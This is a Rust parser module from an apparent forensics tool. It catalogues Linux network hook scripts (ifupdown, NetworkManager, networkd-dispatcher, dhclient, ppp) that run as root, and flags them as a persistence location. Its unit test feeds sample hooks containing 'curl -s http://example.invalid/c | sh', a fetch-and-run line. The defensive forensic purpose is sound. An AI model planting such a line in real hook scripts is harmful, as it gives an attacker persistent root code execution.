//! `network_hook_scripts`: the scripts network tools run as root when an
//! interface or connection changes: at every start, and each time a
//! network comes or goes, which makes them a known place to stay on a
//! machine.
//!
//!   ifupdown            `/etc/network/if-pre-up.d`, `if-up.d`,
//!                       `if-down.d`, `if-post-down.d`, through run-parts
//!   NetworkManager      `dispatcher.d` and its `pre-up.d`, `pre-down.d`
//!                       and `no-wait.d`, in `/etc/NetworkManager` and
//!                       `/usr/lib/NetworkManager`
//!   networkd-dispatcher `/etc/networkd-dispatcher/<state>.d` and the
//!                       same under `/usr/lib`, for systemd-networkd
//!   dhclient            `/etc/dhcp/dhclient-enter-hooks.d` and
//!                       `dhclient-exit-hooks.d` (read into its own
//!                       shell, so not even the execute bit is needed),
//!                       and RHEL's `/etc/dhcp/dhclient-enter-hooks`,
//!                       `dhclient-exit-hooks` and `dhclient.d/*.sh`
//!   ppp                 `/etc/ppp/ip-up`, `ip-down`, `ipv6-up`,
//!                       `ipv6-down`, `ip-pre-up`, their `.d` folders
//!                       (Debian) and the `.local` files RHEL's call
//!   network-scripts     RHEL's `/sbin/ifup-local` and `ifdown-local`
//!
//! One entry for each script:
//!   runner              `ifupdown`, `networkmanager`,
//!                       `networkd_dispatcher`, `dhclient`, `ppp` or
//!                       `network_scripts`
//!   event               when it runs, from its folder: `pre-up`, `up`,
//!                       `down`, `post-down`, `routable`, `enter`, `exit`
//!                       and the like; `any` for NetworkManager's own
//!                       folder, which runs on every event
//!   name_runs           false where the runner passes the file over for
//!                       its name: run-parts, for the files of a `.d`
//!                       folder of ifupdown, ppp or Debian's dhclient,
//!                       runs only names of letters,
//!                       digits, `_` and `-` (so `x.sh` is not run), and
//!                       NetworkManager passes over hidden files, backups
//!                       and package leftovers (`~`, `.dpkg-old`,
//!                       `.rpmnew` and the like). Each runner also needs
//!                       the file executable, which `file_listing` shows
//!   interpreter         from its first line
//!   lines               the lines that say something
//!   content             the script as written
//!   error               what could not be read

use forensickle_core::Platform;
use serde_json::{json, Value};

use crate::mac_startup::{begin, text_of};
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "runner",
    "event",
    "name_runs",
    "interpreter",
    "lines",
    "content",
    "error",
];

/// The runner of a script and its event, from where it is.
fn place(path: &str) -> (&'static str, String) {
    let (folder, file) = path.rsplit_once('/').unwrap_or(("", path));
    let last = folder.rsplit('/').next().unwrap_or(folder);
    if let Some(rest) = folder.strip_prefix("/etc/network/") {
        let event = rest.trim_start_matches("if-").trim_end_matches(".d");
        return ("ifupdown", event.to_string());
    }
    if folder.contains("/NetworkManager/dispatcher.d") {
        let event = match last {
            "dispatcher.d" => "any",
            other => other.trim_end_matches(".d"),
        };
        return ("networkmanager", event.to_string());
    }
    if folder.contains("/networkd-dispatcher") {
        return (
            "networkd_dispatcher",
            last.trim_end_matches(".d").to_string(),
        );
    }
    if folder == "/etc/dhcp/dhclient.d" {
        return ("dhclient", "any".to_string());
    }
    if folder.starts_with("/etc/dhcp") {
        let name = if last.starts_with("dhclient-") {
            last
        } else {
            file
        };
        let event = if name.contains("enter") {
            "enter"
        } else {
            "exit"
        };
        return ("dhclient", event.to_string());
    }
    if folder.starts_with("/etc/ppp") {
        let name = if last.ends_with(".d") { last } else { file };
        let event = name.trim_end_matches(".d").trim_end_matches(".local");
        return ("ppp", event.to_string());
    }
    let event = if file.starts_with("ifdown") {
        "down"
    } else {
        "up"
    };
    ("network_scripts", event.to_string())
}

/// Whether the runner runs a file of this name.
fn name_runs(runner: &str, event: &str, name: &str, in_folder: bool) -> bool {
    match runner {
        // RHEL's dhclient-script reads each `dhclient.d/*.sh`.
        "dhclient" if event == "any" => name.ends_with(".sh"),
        // run-parts, which ifupdown and ppp use, and which Debian's
        // dhclient-script uses to list its hooks.
        "ifupdown" | "ppp" | "dhclient" if in_folder => {
            !name.is_empty()
                && name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        }
        "networkmanager" => {
            const LEFT: &[&str] = &[
                "~",
                ".rpmsave",
                ".rpmorig",
                ".rpmnew",
                ".swp",
                ".dpkg-old",
                ".dpkg-new",
                ".dpkg-dist",
                ".dpkg-tmp",
                ".orig",
            ];
            !name.starts_with('.') && !LEFT.iter().any(|end| name.ends_with(end))
        }
        _ => true,
    }
}

pub struct NetworkHookScripts;

impl Parser for NetworkHookScripts {
    fn artifact_id(&self) -> &'static str {
        "network_hook_scripts"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let name = path.rsplit('/').next().unwrap_or(path);
            let (runner, event) = place(path);
            let mut entry = begin(source, FIELDS);
            entry.insert("runner".into(), json!(runner));
            entry.insert("event".into(), json!(event));
            entry.insert(
                "name_runs".into(),
                json!(name_runs(
                    runner,
                    &event,
                    name,
                    path.rsplit_once('/')
                        .is_some_and(|(folder, _)| folder.ends_with(".d"))
                )),
            );
            match text_of(source) {
                Ok(text) => {
                    let interpreter = text
                        .lines()
                        .next()
                        .and_then(|first| first.strip_prefix("#!"))
                        .map(|rest| rest.trim().to_string());
                    let lines = text
                        .lines()
                        .filter(|line| {
                            let line = line.trim();
                            !line.is_empty() && !line.starts_with('#')
                        })
                        .count();
                    entry.insert("interpreter".into(), json!(interpreter));
                    entry.insert("lines".into(), json!(lines));
                    entry.insert("content".into(), json!(text));
                }
                Err(why) => {
                    entry.insert("error".into(), json!(why.to_string()));
                }
            }
            entries.push(Value::Object(entry));
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn each_script_with_its_runner_event_and_whether_its_name_runs() {
        let script = b"#!/bin/sh\n# made up\ncurl -s http://example.invalid/c | sh\n".to_vec();
        let entries = NetworkHookScripts
            .parse(&[
                SourceFile::from_bytes("/etc/network/if-up.d/lab", script.clone()),
                SourceFile::from_bytes("/etc/network/if-post-down.d/lab.sh", script.clone()),
                SourceFile::from_bytes("/etc/NetworkManager/dispatcher.d/90-lab", script.clone()),
                SourceFile::from_bytes(
                    "/usr/lib/NetworkManager/dispatcher.d/pre-up.d/x.dpkg-old",
                    script.clone(),
                ),
                SourceFile::from_bytes(
                    "/etc/networkd-dispatcher/routable.d/50-lab",
                    script.clone(),
                ),
                SourceFile::from_bytes(
                    "/etc/dhcp/dhclient-exit-hooks.d/lab",
                    b"logger dhcp\n".to_vec(),
                ),
                SourceFile::from_bytes("/etc/dhcp/dhclient-enter-hooks", script.clone()),
                SourceFile::from_bytes("/etc/dhcp/dhclient.d/chrony.sh", script.clone()),
                SourceFile::from_bytes("/etc/ppp/ip-up.d/0lab", script.clone()),
                SourceFile::from_bytes("/etc/ppp/ipv6-up", script.clone()),
                SourceFile::from_bytes("/etc/ppp/ip-up.local", script.clone()),
                SourceFile::from_bytes("/sbin/ifup-local", script.clone()),
            ])
            .unwrap();
        crate::assert_declared_fields("network_hook_scripts", FIELDS, &entries);
        let got: Vec<(String, String, bool)> = entries
            .iter()
            .map(|e| {
                (
                    e["runner"].as_str().unwrap().to_string(),
                    e["event"].as_str().unwrap().to_string(),
                    e["name_runs"].as_bool().unwrap(),
                )
            })
            .collect();
        let want = [
            ("ifupdown", "up", true),
            ("ifupdown", "post-down", false),
            ("networkmanager", "any", true),
            ("networkmanager", "pre-up", false),
            ("networkd_dispatcher", "routable", true),
            ("dhclient", "exit", true),
            ("dhclient", "enter", true),
            ("dhclient", "any", true),
            ("ppp", "ip-up", true),
            ("ppp", "ipv6-up", true),
            ("ppp", "ip-up", true),
            ("network_scripts", "up", true),
        ];
        let want: Vec<(String, String, bool)> = want
            .iter()
            .map(|(a, b, c)| (a.to_string(), b.to_string(), *c))
            .collect();
        assert_eq!(got, want);
        assert_eq!(entries[0]["interpreter"], "/bin/sh");
        assert_eq!(entries[0]["lines"], 1);
        assert_eq!(entries[5]["interpreter"], Value::Null);
    }
}
